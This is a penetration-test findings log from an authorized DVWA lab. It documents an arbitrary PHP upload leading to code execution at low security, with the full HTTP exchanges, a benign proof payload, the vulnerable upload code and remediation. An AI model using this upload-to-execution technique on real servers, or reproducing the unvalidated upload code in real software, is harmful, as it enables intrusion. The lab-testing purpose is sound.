# Findings Log — DVWA File Upload, Security: Low

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: File Upload
- Security level: low
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Arbitrary PHP upload leads to immediate code execution
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/upload/
- Timestamp: 2026-08-18T13:09:03Z
- Description: LOW accepts uploaded files with no validation. Uploading `filelow.php` containing `<?php echo 'UPLOADLOW20260818'; ?>` succeeded, and browsing directly to the uploaded file executed the PHP.
- Evidence:
  - Command: POST multipart upload `/dvwa/vulnerabilities/upload/?proof=upload-low-20260818`, then GET `/dvwa/hackable/uploads/filelow.php?proof=upload-low-exec-20260818`
  - Output: upload succeeded; execution response body was `UPLOADLOW20260818`
  - Screenshot: ![File upload low execution](evidence/upload-low-exec.png)
  - Request/Response:

HTTP Request
```http
POST /dvwa/vulnerabilities/upload/?proof=upload-low-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=1pdtdm7pm0m3fkhqb4clhv1ngc; security=low
Content-Type: multipart/form-data; ...

uploaded: filelow.php
Content-Type: application/x-php
<?php echo 'UPLOADLOW20260818'; ?>
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>../../hackable/uploads/filelow.php succesfully uploaded!</pre>
```

Execution request
```http
GET /dvwa/hackable/uploads/filelow.php?proof=upload-low-exec-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
```

Execution response
```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPLOADLOW20260818
```
- Why these exchanges prove the finding: the application stored the PHP file in a web-accessible directory and the server executed it on retrieval.
- Impact: Full server-side code execution in the web application context.
- Remediation: Disallow executable uploads, store files outside the web root, and validate both content and extension.
- Vulnerable code:

```php
$target_path  = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
$target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );
...
move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path )
```
- Why it is vulnerable: there is no type, extension, or content validation before storing the file in an executable web path.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\upload\source\low.php`
